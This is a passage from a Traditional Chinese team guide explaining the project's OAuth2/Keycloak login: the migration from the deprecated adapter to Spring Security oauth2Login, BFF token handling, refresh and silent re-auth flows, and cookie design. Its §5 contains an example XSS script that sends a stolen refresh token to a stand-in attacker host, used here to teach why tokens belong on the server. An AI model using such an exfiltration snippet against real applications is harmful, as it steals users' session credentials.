# 專案導讀 — 我們怎麼做登入:OAuth2、Keycloak,與從 Java 8 Adapter 到 Spring Security 的遷移故事

> **這份文件給誰看:** 團隊技術分享用的導讀,寫給「不一定熟 OAuth2,但想知道這個專案的登入為什麼長這樣」的同事。刻意以繁體中文撰寫(本 repo 其他文件皆為英文);所有技術名詞、類別名稱、設定鍵值保留英文原文。
>
> **想深入時的下一步:** `docs/auth-workflow.md`(英文完整版 walkthrough,含每條流程的 wire-level 細節與「什麼時候會再看到登入頁」矩陣)、`pmc-epmmformquerygui-COMPLETE.md`(完整敘事參考)、`docs/keycloak-realm-checklist.md`(正式環境 realm 設定值)。

---

## 目錄

- §1 — 什麼是 OAuth2、為什麼用 Keycloak
  - OAuth2、OIDC、SSO——三個名詞一次分清楚(用 Google 舉例)
- §2 — 傳統純 SPA 自己做 OAuth2:優點與代價
- §3 — 從前的做法:Java 8 + Keycloak Adapter
- §4 — 現在的做法:Java 17 + Spring Security oauth2Login
  - Flow A — 首次登入(Authorization Code Flow)
  - Flow B — Token Refresh(三層防線)
  - Flow C — Silent Re-auth(prompt=none)
  - 深入:為什麼 prompt=none 不用重打帳密(兩個獨立 session)
  - 深入:三顆 cookie 與 __Host-JSESSIONID 的一生
- §5 — 三個「以前會出事、現在不會」的具體例子
  - 配對一:XSS 偷走 token(最致命的一條)
  - 配對二:手寫 token refresh → 一次網路抖動全員被踢
  - 配對三:Silent SSO 檢查撞上第三方 cookie 封鎖
- §6 — 多 pod 才會遇到的隱形依賴:Istio 黏著度(useSourceIp vs httpCookie)
- §7 — 什麼時候會再看到登入頁?
- §8 — 從 build 到上線:SPA 怎麼被包進 Spring Boot、request/response 怎麼進出
  - 8.1 大圖:兩份原始碼 → 一個 jar → 一個容器
  - 8.2 為什麼是多階段(multi-stage)Dockerfile
  - 8.3 Dockerfile 逐段拆解(含「三個名字必須對齊」)
  - 8.4 Spring Boot 怎麼服務這些檔案(resource handler 用法)
  - 8.5 一個 request 怎麼進來、一個 response 怎麼出去
  - 8.6 新人常踩的坑
- 結語

---

## §1 — 什麼是 OAuth2、為什麼用 Keycloak

先從問題說起:如果每個系統都自己做登入,密碼就散落在每個系統的資料庫裡,每個系統都要自己扛「保管密碼、防暴力破解、做 MFA、做密碼重設」這整套苦工。而且使用者每進一個系統就要登入一次。

OAuth2 的核心想法是:**應用程式不要碰密碼**。把「驗證使用者」這件事整個委託給一台大家都信任的中央伺服器,應用程式只拿到一組短命的通行證(token),憑證去做事。

| 名詞 | 一句話解釋 |
|---|---|
| **OAuth2** | 一個授權協定:app 把瀏覽器轉去授權伺服器登入,再拿回 token 代表使用者做事。app 從頭到尾看不到密碼 |
| **OIDC** (OpenID Connect) | 疊在 OAuth2 上面的身分層:多發一顆 **ID token**,以密碼學方式證明「這個人是誰」。OAuth2 管「你能做什麼」,OIDC 管「你是誰」 |
| **Keycloak** | 我們用的授權伺服器(open-source IdP)。登入頁、密碼、SSO session 都由它保管;我們的 app 在它那裡註冊為一個 **client** |

三個角色對到我們的專案:

| OAuth2 角色 | 在本專案裡是誰 |
|---|---|
| Resource Owner(資源擁有者) | 使用者本人 |
| Client(客戶端) | 我們的 Spring Boot app —— 是 *confidential client*,持有只存在於 pod 環境變數裡的 `client_secret` |
| Authorization Server(授權伺服器) | Keycloak |

登入成功後 Keycloak 一次發三顆 token:

| Token | 壽命(本專案) | 用途 |
|---|---|---|
| **Access token** | 約 5 分鐘 | 打下游 API 用的「現金」,故意設短——被偷走幾分鐘內就失效 |
| **Refresh token** | 跟著 SSO session | 用來換新 access token 的「提款卡」,只在 server 對 server 之間流動 |
| **ID token** | 登入當下 | 身分證明;登出時還要靠它讓 Keycloak 跳過確認畫面 |

### OAuth2、OIDC、SSO——三個名詞一次分清楚(用 Google 舉例)

實務上最常見的混淆,是把 OAuth2、OIDC、SSO 當成同一件事的三種說法。它們其實不是同一類東西:**OAuth2 和 OIDC 是協定,SSO 是體驗**。

- **OAuth2 是授權協定**——規範「這個 app 可以*代表我*做什麼」的委託機制,管的是*權限*。
- **OIDC 是疊在 OAuth2 上的身分層**——同一套轉址流程,多發一顆 ID token,回答「這個人*是誰*」,管的是*身分*。
- **SSO 是體驗、是結果**——「登入一次,到處通行」。它根本不是協定,而是中央伺服器保有自己的登入 session 所產生的*效果*。

三者互相獨立:只有一個 app 的時候,OAuth2 照跑,但沒有 SSO 可言;反過來,不用 OAuth2/OIDC 也能做出 SSO(SAML、Kerberos 走的就是別的協定);而 OIDC 則永遠跑在 OAuth2 的流程上。

用每個人都用過的 Google 來對照,三者的差別一目了然:

1. **相簿列印服務要讀你的 Google Drive 照片——這是 OAuth2(授權)。** 你被轉到 Google 的同意畫面,按下允許,列印服務就拿到一顆 token,可以代表你「讀照片」——但它拿不到你的密碼,甚至不在乎你是誰。被委託出去的是*權限*。
2. **某個網站上的「使用 Google 帳號登入」按鈕——這是 OIDC(身分)。** 一樣的轉址舞步,但這次網站要的不是你的資料,而是**確認你是誰**——所以多拿到一顆 ID token 當身分證明。同一套 OAuth2 流程,加上身分這一層,就是 OIDC。
3. **早上登入 Gmail,接著開 YouTube、Drive、Calendar 都不用再登入——這是 SSO(體驗)。** 因為 `accounts.google.com` 保有一份中央登入 session,每個 Google 服務都去問它「這個人登入過了嗎」。過程中沒有新協定出場——這是共用中央登入狀態產生的*效果*。

對回本專案:Keycloak 就是我們公司的 `accounts.google.com`,接上同一個 realm 的各系統就是 Gmail/YouTube/Drive,而本專案是其中之一。

| 名詞 | 是什麼 | Google 的例子 | 在本專案 |
|---|---|---|---|
| **OAuth2** | 授權協定(能做什麼) | 列印服務讀你的 Drive 照片 | Flow A 的 authorization code flow;app 拿 access token 打下游 API |
| **OIDC** | 身分層(你是誰) | 「使用 Google 帳號登入」 | app 靠 ID token 認得使用者(`UserInfoService` 讀的就是這些 claims) |
| **SSO** | 登入一次、到處通行的體驗 | 登入 Gmail 後開 YouTube 免登入 | Keycloak 的 SSO session:同 realm 系統互通,也是 Flow C silent re-auth 能無感成功的前提 |

> **為什麼 DevOps 特別需要分清楚:** 在 Keycloak realm 設定裡,這是不同層的旋鈕。**Access Token Lifespan**(約 5 分鐘)調的是 OAuth2 的 token 壽命;**SSO Session Idle / Max**(10h / 12–14h)調的是 SSO 的中央 session。分清楚概念,才知道 `docs/keycloak-realm-checklist.md` 裡每個值在動哪一層——以及為什麼有「SSO Session Idle 必須 ≥ servlet session 的 8h」這條鐵律(調錯的症狀:使用者隔天回來會莫名看到登入頁,而不是無感續登)。

> 想看完整的 token 生命週期圖與 DevOps 視角的設定旋鈕,請讀 `docs/auth-workflow.md` 開頭的「Intro — OAuth2 with Keycloak」primer。

---

## §2 — 傳統純 SPA 自己做 OAuth2:優點與代價

在講我們的做法之前,先看另一條很多團隊走的路:**讓前端自己做 OAuth2**。React SPA 引入 keycloak-js,在瀏覽器裡完成整個登入流程,token 由 JavaScript 保管;後端(如果有的話)退化成純 resource server,只負責驗 JWT。

**優點:**

- 前後端徹底分離,後端完全無 session、無狀態,任何一個 pod 都能服務任何請求,水平擴充最省事
- 前端全權掌控登入時機與 UX(什麼時候跳登入、什麼時候刷新)
- 後端程式最簡單:驗簽章、看 `exp`,結束

**代價:**

- **Token 存在瀏覽器裡**——任何一個 XSS 漏洞都可能把 access token 連同 refresh token 一起偷走帶去離線使用。這是最致命的一條
- SPA 是 *public client*,沒有 `client_secret`,只剩 PKCE 保護 code 交換
- 傳統的 silent refresh 靠隱藏 iframe 讀 Keycloak 的 SSO cookie——正好撞上現代瀏覽器封鎖第三方 cookie 的潮流,愈來愈不可靠
- Token 的保管、刷新、過期處理全部變成前端 JavaScript 的責任

我們選的是相反的路:**BFF(Backend-for-Frontend)**——token 全部留在 server 端,瀏覽器只拿到普通的 session cookie。§4 會展開。

> **鐵律(出自 `CLAUDE.md`):兩種模型絕對不能混用。** 前端若用了 keycloak-js,打受保護的 `/rs/**` XHR 會吃到後端的 302 轉 Keycloak,而 XHR 跟不過去(俗稱 "CORS on 302")。真要走前端拿 token 的路,後端就得整個改成 resource server,不能一半一半。
>
> 兩種模型的完整七軸比較表(XSS、client 型別、擴充性、silent SSO……)在 `docs/auth-workflow.md` §5,這裡不重複。

---

## §3 — 從前的做法:Java 8 + Keycloak Adapter

時間拉回 Java 8 的年代。當時 Spring Security 還沒有第一方的 OAuth2 client 支援,想接 Keycloak,官方給的路就是 **Keycloak adapter**:加一個 `keycloak-spring-boot-starter` 依賴,繼承 Keycloak 提供的 `KeycloakWebSecurityConfigurerAdapter`,再用 `keycloak.*` 這套 adapter 自家的設定體系(`keycloak.realm`、`keycloak.auth-server-url`、`keycloak.resource`、`keycloak.credentials.secret`)把 app 接上去:

```java
// 示意:當年的寫法(非本專案程式碼,此 API 已被棄用)
@KeycloakConfiguration
public class OldSecurityConfig extends KeycloakWebSecurityConfigurerAdapter {

    @Override
    protected void configure(HttpSecurity http) throws Exception {
        super.configure(http);
        http.authorizeRequests().anyRequest().authenticated();
    }
    // 另外還得自己補 KeycloakConfigResolver、
    // SessionAuthenticationStrategy 等一票 boilerplate…
}
```

它能動,我們也靠它跑了很多年。但痛點隨著時間愈來愈重:

1. **綁死在 Java 8 與舊 Spring 世代。** Adapter 只支援舊版 Spring Boot / Spring Security,等於整個技術棧被它釘在原地——想升 Java、升框架、用新特性,第一個擋路的就是它。
2. **Keycloak 官方棄用了 adapter。** Keycloak 在 [2022 年 2 月的官方公告](https://www.keycloak.org/2022/02/adapter-deprecation)宣布棄用大多數 adapter,並在 [2023 年 3 月的後續更新](https://www.keycloak.org/2023/03/adapter-deprecation-update)明確表示 Spring Boot adapter 不會支援 Spring Boot 3 / Spring Security 6,之後便停止隨新版 Keycloak 發布。繼續用,等於把登入安全跑在一套沒人維護的程式碼上。官方指的明路只有一條:**改用框架原生的 OAuth2/OIDC 支援**。
3. **Token refresh 得自己來,而且會出包。** Adapter 對 refresh 的支援很薄,實務上要自己手寫刷新邏輯——寫得不夠周全,就是偶發 401、使用者莫名被踢回登入頁,再花好幾天追一個「有時候會發生」的 bug。

> 公平地說:**當年這麼做並沒有錯。** 那個時代 adapter 就是唯一的正解。是世界變了——Spring Security 後來把 OAuth2/OIDC 做成了第一方功能,把 adapter 的存在理由整個掏空了。

---

## §4 — 現在的做法:Java 17 + Spring Security oauth2Login

遷移的核心決定只有一句話:**把「自家 adapter」換成「框架原生」。** Spring Security 6 的 `oauth2Login` 是 Spring 第一方、持續維護、跟著 Spring Boot 一起升級的 OAuth2/OIDC client——這正是 Keycloak 官方公告裡建議的方向。

改完之後最大的體會是:**OAuth2 協定裡那些又細又容易寫錯的步驟,Spring Security 全部都做好了,我們只是在設定它,而不是在實作它。**

| OAuth2 的苦工 | 現在誰做 |
|---|---|
| 組授權請求、轉向 Keycloak(含 `state`、`nonce` 防偽) | Spring Security 內建 |
| 驗證 callback、用 code + `client_secret` 換 token | Spring Security 內建 |
| 驗 ID token 簽章(自動抓 Keycloak 的 JWKS 公鑰) | Spring Security 內建 |
| 建立 session、寫入 SecurityContext | Spring Security 內建 |
| Token 保管與刷新 | Spring Security 的 `OAuth2AuthorizedClientManager` |
| RP-initiated logout(連 Keycloak 的 SSO 一起登出) | Spring Security 內建 handler |

這些在 §3 的年代,是「adapter 做一半、自己補一半」。現在整份設定的核心就只是 `application.yml` 裡這一段(本專案實際設定):

```yaml
spring:
  security:
    oauth2:
      client:
        registration:
          keycloak:
            client-id: ${KEYCLOAK_CLIENT_ID}
            client-secret: ${KEYCLOAK_CLIENT_SECRET}
            authorization-grant-type: authorization_code
            scope: openid, profile, email
            redirect-uri: "{baseUrl}${app.context-prefix}/login/oauth2/code/{registrationId}"
        provider:
          keycloak:
            issuer-uri: ${KEYCLOAK_ISSUER_URI}
```

`SecurityConfig` 裡的 `oauth2Login()` DSL 也只是幾行:指定兩個 baseUri(因為本專案刻意不設 `server.servlet.context-path`,所有 URL 都明寫 `/gui_epmmFormQuery` 前綴)、掛上自訂的 resolver 和 handler,結束。

在這個地基上,本專案自己加的東西只有三件,也就是它的特色:

- **三層 token refresh**(Flow B)——確保 access token 永遠是新鮮的
- **Silent re-auth**(Flow C)——session 過期也不打擾使用者
- **BFF 架構**——token 永遠不進瀏覽器;瀏覽器只有三顆 cookie(`__Host-JSESSIONID`、`ea_login_hint`、`XSRF-TOKEN`),沒有任何一顆是 token

接下來用三張循序圖走完整個安全機制。這是本文的重點:看懂這三條流程,就看懂了這個專案。

### Flow A — 首次登入(Authorization Code Flow)

使用者第一次來,什麼 cookie 都沒有。這是教科書等級的 OAuth2 authorization code flow,全程由 Spring Security 驅動:

```mermaid
sequenceDiagram
    autonumber
    actor U as 使用者
    participant B as Browser
    participant A as Spring Boot App<br/>(BFF)
    participant K as Keycloak

    B->>A: GET /gui_epmmFormQuery/web/(無 session)
    A-->>B: 302 → /gui_epmmFormQuery/oauth2/authorization/keycloak
    B->>A: GET(跟隨轉址)
    A-->>B: 302 → Keycloak /auth(帶 client_id、redirect_uri、state、nonce)
    B->>K: GET /auth
    K-->>B: 登入頁
    U->>K: 輸入帳號密碼(app 從頭到尾看不到密碼)
    K-->>B: 302 → callback(帶一次性 code)
    B->>A: GET /gui_epmmFormQuery/login/oauth2/code/keycloak?code=…
    A->>K: POST /token(code + client_secret,server 對 server)
    K-->>A: access token + refresh token + ID token
    Note over A: 驗 ID token 簽章 → 建立 HttpSession<br/>token 存進 InMemoryOAuth2AuthorizedClientService<br/>LoginSuccessHandler 種下 ea_login_hint cookie
    A-->>B: 302 → 原本要去的頁面(帶 __Host-JSESSIONID cookie)
```

注意第 10–11 步:token 交換發生在 **server 對 server** 的通道上,瀏覽器只經手一次性的 `code`,拿到的只有 session cookie。這就是 BFF 的核心性質。

### Flow B — Token Refresh(三層防線,共用一個 Manager)

Access token 約 5 分鐘就過期(故意的)。要讓使用者無感,就得在它過期前偷偷換新。本專案有三層防線,全部共用 `TokenRefreshConfig` 裡那一個 `OAuth2AuthorizedClientManager`:

```mermaid
sequenceDiagram
    autonumber
    participant B as Browser
    participant F as TokenRefreshFilter<br/>(每個請求)
    participant M as OAuth2AuthorizedClientManager<br/>(共用,60 秒緩衝)
    participant K as Keycloak

    B->>F: 任何已登入的請求
    F->>M: access token 快過期了嗎?
    alt 還新鮮
        M-->>F: 直接用,不打 Keycloak
    else 60 秒內到期
        M->>K: POST /token(grant_type=refresh_token,server 對 server)
        K-->>M: 新的 access token
        Note over M: 更新 InMemoryOAuth2AuthorizedClientService
        M-->>F: 換好了
    end
    F-->>B: 請求照常進行,使用者毫無感覺
    Note over F,K: 另外兩層共用同一個 Manager:<br/>② WebClient 打下游 API 前再檢查一次(reactive)<br/>③ ScheduledTokenRefreshTask 每 60 秒掃 SessionRegistry,<br/>替掛網中的使用者保溫 token
```

為什麼要三層?第一層顧「有在點頁面的人」,第二層顧「正要打 API 的呼叫」,第三層顧「頁面開著但人去開會了」的閒置使用者。任何一層換到新 token,另外兩層立刻受益,因為 token 存在同一個地方。

> **失敗時只認 `invalid_grant`:** 第三層(`ScheduledTokenRefreshTask`)刷新失敗時,只有 `invalid_grant`——唯一能證明 refresh token 本身真的死了的錯誤——才會丟掉 token 並讓該使用者的 session 失效;網路抖動、5xx、逾時等其他錯誤一律**保留** token,下一個 tick 再試。這條規則不是小細節,它修掉了一個真實的舊 bug,故事見 §5 配對二。

### Flow C — Silent Re-auth(session 死了,SSO 還活著)

App 的 session 只有 8 小時,但 Keycloak 的 SSO session 設 10 小時(刻意大於 8,見 `docs/keycloak-realm-checklist.md`)。所以「隔天早上回來」或「pod 重啟」時,常見的狀態是:**app 不認得你了,但 Keycloak 還認得**。這時不該讓使用者重打帳密——用 `prompt=none` 靜默重登:

```mermaid
sequenceDiagram
    autonumber
    participant B as Browser
    participant A as Spring Boot App
    participant K as Keycloak

    B->>A: GET 受保護頁面(session 已過期,但帶著 ea_login_hint cookie)
    Note over A: SilentAuthRequestResolver 看到 ea_login_hint<br/>→ 授權請求加上 prompt=none
    A-->>B: 302 → Keycloak /auth?…&prompt=none
    B->>K: GET /auth(帶著 Keycloak 自己的 SSO cookie)
    alt SSO session 還活著
        K-->>B: 302 → callback(帶 code,完全不出登入頁)
        B->>A: callback → 換 token、建新 session(同 Flow A 的 10–13 步)
        Note over B,A: 使用者只看到一瞬間的轉址,無感
    else SSO 也死了
        K-->>B: 302 → callback(帶 error=login_required)
        B->>A: callback(error)
        Note over A: SilentAuthFailureHandler 清掉 ea_login_hint cookie<br/>(這是防無限轉址迴圈的關鍵)
        A-->>B: 302 → 改走互動式登入(回到 Flow A)
    end
```

失敗分支的那一步「清 cookie」看似不起眼,其實是整個機制的安全閥:不清掉的話,下一個請求又會帶著 hint 再試一次 `prompt=none`,又失敗、又重試——無限迴圈。

#### 深入:為什麼 `prompt=none` 不用重打帳密

Flow C 能無感成功,關鍵在背後其實有**兩個各自獨立的 session**,而上面情境裡只死了一個:

| Cookie | 送到哪個網域 | 證明什麼 | 情境裡的狀態 |
|---|---|---|---|
| `__Host-JSESSIONID` | app 網域(`myapp.example.com`) | 跟 BFF 的 servlet session | **這個死了**(閒置 8h) |
| `KEYCLOAK_IDENTITY` | Keycloak 網域 | Keycloak 自己的 SSO session | **這個還活著**(SSO Idle 10h) |
| `ea_login_hint` | app 網域 | 不證明身分,只是「這台瀏覽器登入過、值得試 silent」的旗標 | 30 天 |

使用者的「登入」其實**從來不是活在我們 app 裡**,而是活在 Keycloak 的 SSO session。掉了 `__Host-JSESSIONID` 只是掉了「app 這邊的一份副本」。`prompt=none` 的意思是「只用瀏覽器已經帶著的東西驗證,若需要出任何 UI 就回錯誤、不要真的出畫面」——而瀏覽器對 Keycloak 網域還帶著的,正是那顆還活著的 `KEYCLOAK_IDENTITY`。Keycloak 一看認得自己的 SSO session,就直接發新 code、零 UI。

> **realm 鐵律的由來:** `SSO Session Idle(10h)≥ servlet session 逾時(8h)` 這條規則就是為了保證——每當 `__Host-JSESSIONID` 過期時,`KEYCLOAK_IDENTITY` 一定還有效,silent 這條路不會撲空。這也呼應 §1 為什麼要把「OAuth2 的 token 壽命」跟「SSO 的 session 壽命」分清楚:它們是 Keycloak realm 裡不同層的旋鈕。

### 深入:三顆 cookie 與 `__Host-JSESSIONID` 的一生

前面反覆提到「瀏覽器只有三顆 cookie,沒有一顆是 token」。這一節把這三顆攤開,再把其中最核心的 `__Host-JSESSIONID` 從出生追到死亡——它是誰發的、誰在讀它、裡面裝什麼、什麼時候消失。

#### 瀏覽器持有什麼、永遠沒有什麼

| Cookie | 誰發的 | 用途 | 壽命 |
|---|---|---|---|
| `__Host-JSESSIONID` | Tomcat(servlet 容器) | servlet session id,對應到 server 端那份 `SecurityContext` | session cookie;server 端閒置 8h 逾時 |
| `ea_login_hint` | `LoginSuccessHandler` | 「這台瀏覽器登入過」→ 啟用 Flow C silent re-auth | 30 天,`HttpOnly`、`Secure` |
| `XSRF-TOKEN` | `CookieCsrfTokenRepository` | CSRF double-submit token,給 SPA 的 JS 讀 | session cookie;`SameSite=Lax` |

**永遠沒有:`access token`、`refresh token`、`ID token`——一顆都不進瀏覽器。** 這就是 BFF 的一句話定義。

#### `__Host-JSESSIONID`:設定與 `__Host-` 前綴的意義

`application.yml` 裡的設定:

```yaml
server:
  servlet:
    session:
      timeout: 8h
      cookie:
        name: __Host-JSESSIONID
        same-site: lax      # 不是 Strict:Strict 會弄壞跨站的 Keycloak callback(deviation D3)
        secure: true
        http-only: true
```

`__Host-` 不是隨便取的名字,而是一個**由瀏覽器強制執行的前綴**:瀏覽器只在同時滿足「`Secure`、`Path=/`、沒有 `Domain` 屬性」時才肯收下這顆 cookie,等於把它牢牢釘死在「這個 host、只走 HTTPS」上,任何子網域或降級 HTTP 都拿不到、也竄改不了(review F8)。代價是:純 HTTP 的本機開發會被瀏覽器拒收,所以本機跑要用 `SERVER_SERVLET_SESSION_COOKIE_NAME=JSESSIONID` 覆寫掉這個名字(順帶把 `cookie-secure` 關掉)。

#### 誰在存取它、什麼流程用到它

cookie 本身由內嵌 Tomcat 的 session manager 簽發(app 只在 `application.yml` 幫它命名);真正把「登入狀態」寫進/讀出那份 session 的,是下面這幾個角色:

| 角色 / class | 對這顆 session 做什麼 | 在哪個流程 |
|---|---|---|
| Tomcat session manager | 建立 session、發 `Set-Cookie: __Host-JSESSIONID`、依 8h timeout 過期 | 全程 |
| `SecurityContextHolderFilter` + `HttpSessionSecurityContextRepository` | 每個請求從 session 讀出 / 寫入 `SecurityContext`(= `OAuth2AuthenticationToken`,也就是「你是誰」) | Flow A 登入後的每個請求 |
| `HttpSessionRequestCache`(`SecurityConfig` 的 `@Bean`) | 未登入時把「原本要去的 URL」存進 session;登入成功後由 `LoginSuccessHandler` 讀回來轉址 | Flow A 攔截與收尾 |
| `HttpSessionOAuth2AuthorizationRequestRepository`(Spring 預設) | 把飛行中的 OAuth2 `state`/`nonce` 存進 session,callback 時比對 | Flow A / Flow C 送出授權請求 → callback |
| `SessionRegistry`(+ `HttpSessionEventPublisher`) | 記錄「哪些 principal 有活著的 session」 | Flow B 第三層 scheduler 掃描的依據 |
| logout(`SecurityConfig`) | `invalidateHttpSession(true)` 作廢 session、`deleteCookies("__Host-JSESSIONID")` 刪 cookie、`clearAuthentication(true)` | 結語的登出流程 |

#### 裡面裝什麼(以及沒裝什麼)

這顆 session 裝的是三樣**識別/流程狀態**,全部在 pod 記憶體裡:

- `SecurityContext`——`OAuth2AuthenticationToken`,代表「你是誰」(`Authentication.getName()` = OIDC 的 `sub`)。
- saved request——你被攔下來之前原本要去的 URL。
- 飛行中的 OAuth2 `state` / `nonce`——登入舞步進行中的防偽值。

**它裡面沒有任何 token。** 這點常被誤會:`__Host-JSESSIONID` 只帶你到「你是誰」,不帶你到「你的 token」。

#### token 存哪?為什麼用 `sub` 當 key,而不是 session

token 存在另一個完全不同的地方——`InMemoryOAuth2AuthorizedClientService`,一個 JVM 層級的 map,key 是 `("keycloak", sub)`,**用使用者的 OIDC `sub`,不是用 session id**(`application.yml` 的 `user-name-attribute: sub`,review F15;OIDC 明文禁止依賴 `preferred_username` 的穩定性,後者只被 `UserInfoService` 拿來當顯示名)。為什麼刻意這樣設計?因為有三種消費者根本沒有 HTTP session 可用:

| 消費者 | 用什麼查 token | 若改用 Spring 預設的 session-scoped 儲存 |
|---|---|---|
| `TokenRefreshFilter`(每請求,Flow B ①) | `("keycloak", auth.getName())` | 可以——它有 request |
| WebClient(打下游 API,Flow B ②) | 共用 manager,同一個 key | 不可靠——背景執行緒沒有 request context |
| `ScheduledTokenRefreshTask`(60s,Flow B ③) | 掃 `SessionRegistry` 的 principal | **不可能**——scheduler 根本沒有 session |
| 第二個分頁 / 第二個 session,同一人 | 不同 `__Host-JSESSIONID`,同一個 `sub` → **同一份 token** | 不行——每個 session 各存一份,無法共享 |

一句話:**`__Host-JSESSIONID` → `SecurityContext` → `sub` → token store**。session cookie 只是通往身分的鑰匙;身分(`sub`)才是通往 token 的鑰匙。用 `sub` 當 key,是三層 refresh 與多分頁共享同一份 token 能成立的地基(代價:兩條路徑可能同時刷同一顆 refresh token,所以 realm 要 **Revoke Refresh Token: OFF**,見 §5 配對二)。

#### 生命週期:出生 → 存活 → 死亡

- **出生:** Flow A 過程中就會建立 session(先用來存 saved request 與 `state`)。登入成功那一刻,Spring Security 預設的 session-fixation 防護 `changeSessionId` 會**換掉 session id**、發一顆全新的 `__Host-JSESSIONID`——這也是循序圖裡「302 回原頁 + `Set-Cookie: __Host-JSESSIONID`」出現在登入成功那一步的原因。
- **存活:** 之後每個請求帶著它,`SecurityContextHolderFilter` 就從 session 載出 `SecurityContext`。它是 **session cookie**(沒有 `Max-Age`/`Expires`),關掉瀏覽器就消失;server 端則有 **8h 閒置逾時**。
- **死亡(五種):** ① 關瀏覽器(session cookie 消失);② server 端閒置滿 8h;③ 明確登出(`invalidateHttpSession` + `deleteCookies`);④ `ScheduledTokenRefreshTask` 發現 refresh token 已死(`invalid_grant`,F10)主動讓該 principal 的 session 失效——此時 `/rs/**` 的 XHR 收 401、頁面導覽則被導回原 URL 重走驗證;⑤ pod 重啟(in-memory session 隨記憶體一起消失)。

死掉之後會發生什麼,取決於 Keycloak 的 SSO session 還在不在——這就接回 Flow C 與 §7 的矩陣。

---

## §5 — 三個「以前會出事、現在不會」的具體例子

前面 §2 講了純 SPA 的代價、§3 講了 Java 8 adapter 的痛、§4 講了 BFF 怎麼做。這一節把前面所有對比收攏成**三個具體故事**,每個都是同一個骨架:**情境 → 舊做法怎麼出事 → BFF 怎麼從根本擋掉**。

### 配對一:XSS 偷走 token(最致命的一條)

**情境:** app 某處(第三方元件、富文字欄位、廣告 SDK)被注入了一段惡意 JavaScript。

**❌ 純 SPA(token 存瀏覽器):災難性外洩。** token 存在 JavaScript 摸得到的地方,攻擊者一行就打包送走:

```js
// XSS 注入的腳本 —— 一次把 refresh token 偷走
fetch('https://evil.example/collect', {
  method: 'POST',
  body: localStorage.getItem('kc_refresh_token')   // refresh token 直接外流
});
```

`refresh token` 一旦離開瀏覽器,攻擊者就能在**自己的機器上、離線、長時間**地拿它一直換新的 `access token`——即使受害者早就關了分頁、換了裝置。這不是「一個分頁被劫持」,而是「一份可攜帶、可長期使用的身分」被複製走了。

**✅ BFF(token 全留 server):同樣的 XSS,拿不到 token。** 三顆 token 全鎖在 pod 記憶體的 `InMemoryOAuth2AuthorizedClientService`,瀏覽器只有 `HttpOnly` 的 `__Host-JSESSIONID`:

```js
// 同一段 XSS,在 BFF 底下能拿到什麼?
localStorage.getItem('kc_refresh_token');   // → null,壓根沒存
document.cookie;                             // → 讀不到 __Host-JSESSIONID(HttpOnly)
```

被劫持的分頁**頂多**能趁著還開著、cookie 還有效時替使用者呼叫幾個 `/rs/**`(session riding),危害真實但**有界**:分頁一關就結束,而且它**帶不走**任何可離線重放的東西。XSS 從「複製一份永久身分」被降級成「臨時借用一下」。這一軸就是 IETF《OAuth 2.0 for Browser-Based Apps》把 BFF 列為瀏覽器應用首選架構的決定性理由。

### 配對二:手寫 token refresh → 一次網路抖動,全員被踢

**情境:** `access token` 只有 5 分鐘壽命,得在過期前偷偷換新。某個瞬間 Keycloak 網路抖了 30 秒(升級、GC、封包遺失)。

**❌ Java 8 + Keycloak adapter 時代:抖一下 = 全部登出。** adapter 對 refresh 支援很薄,得自己手寫刷新迴圈,而最常見的致命寫法是**把「刷新失敗」全部當成「token 死了」**:

```java
// 舊時代常見的錯誤寫法(示意)
try {
    newToken = refresh(refreshToken);
} catch (Exception e) {
    logoutUser();     // ← 任何例外都登出:網路抖一下也照踢不誤
}
```

於是那 30 秒內,每一個正好要刷新的閒置使用者都被登出——一個「有時候大家會同時被踢回登入頁、又重現不了」的 bug,追好幾天。

**✅ BFF 三層 refresh + `invalid_grant`-only 規則:抖動被吸收。** 三層共用同一個 `OAuth2AuthorizedClientManager`,而 `ScheduledTokenRefreshTask` 對失敗做精準分類:

```
POST /token(refresh_token grant)失敗時:
 ├─ ClientAuthorizationException: invalid_grant  → refresh token 真的死了 → 移除 token + 讓該使用者 session 失效
 └─ 其他任何錯誤(網路抖動、5xx、逾時)           → 保留 token,下一個 tick 再試
```

同樣那 30 秒抖動:刷新失敗,但錯誤**不是** `invalid_grant`,token 原封不動,60 秒後 scheduler 再試就補回來了。**沒有人被登出。** 這條規則的方向不能反(把非 `invalid_grant` 也當死 = 退回舊 bug),也是 realm 要 **Revoke Refresh Token: OFF** 的原因——開了 rotation,兩條路徑同時刷同一顆 refresh token 會讓第二次刷新 `invalid_grant`,反而自己製造配對二的災難。

### 配對三:Silent SSO 檢查撞上第三方 cookie 封鎖

**情境:** 使用者的 app session 過期了,但 Keycloak 的 SSO session 還活著——理想上該無感續登,別打擾使用者。

**❌ 純 SPA:靠隱藏 iframe,正被現代瀏覽器封殺。** `keycloak-js` 的經典 silent check 是塞一個**隱藏 iframe** 去載 Keycloak 的檢查頁,靠 iframe 內能不能讀到 Keycloak 的 SSO cookie 來判斷。問題是那顆 SSO cookie 在 iframe 裡屬於**第三方情境(third-party context)**,而 Chrome / Safari / Firefox 正全面封鎖第三方 cookie:

```
app 網域:       myapp.example.com
Keycloak 網域:  keycloak.example.com   ← 在 iframe 裡對它而言是「第三方」
瀏覽器:「跨站 iframe 想讀第三方 cookie?擋。」
→ silent check 誤判成要重登,明明 SSO 還活著
```

這條路正在跟瀏覽器的隱私政策正面對撞,只會愈來愈不可靠。

**✅ BFF:top-level `prompt=none` 轉址,完全不碰第三方 cookie。** BFF 的 silent re-auth(Flow C)走的是瀏覽器**最上層的整頁轉址**,不是 iframe。瀏覽器整頁跳去 `keycloak.example.com`,此時 Keycloak 的 SSO cookie 是**第一方**,一定送得到:

```
B(整頁 302)→ https://keycloak.example.com/.../auth?...&prompt=none
   ↑ 瀏覽器現在人就在 keycloak.example.com,SSO cookie 是第一方 → 一定帶得上
K → 認得自己的 SSO session → 直接回一個 code,完全不出登入頁 → 使用者只看到轉址閃一下
```

因為走的是第一方 top-level 轉址,它**天生免疫**於第三方 cookie 封鎖——這正是純 SPA 那條路正在失去的能力。

---

## §6 — 多 pod 才會遇到的隱形依賴:Istio 黏著度(`useSourceIp` vs `httpCookie`)

前面 §4 說過三份登入狀態都在 **pod 記憶體裡**。單一 pod 時這沒問題;一旦副本數 > 1,就冒出一個新問題:**同一個使用者的每個請求,必須每次都落到同一個 pod**,否則狀態對不上。這件事不是效能優化,是**對錯問題**。

### 為什麼黏著度是對錯問題

三份 per-pod in-memory 狀態,任何一份被送到別的 pod 都會壞:

| # | 記憶體狀態 | 落到別的 pod 會怎樣 |
|---|---|---|
| 1 | `HttpSession`(`SecurityContext` + saved request) | 認不得你是誰 |
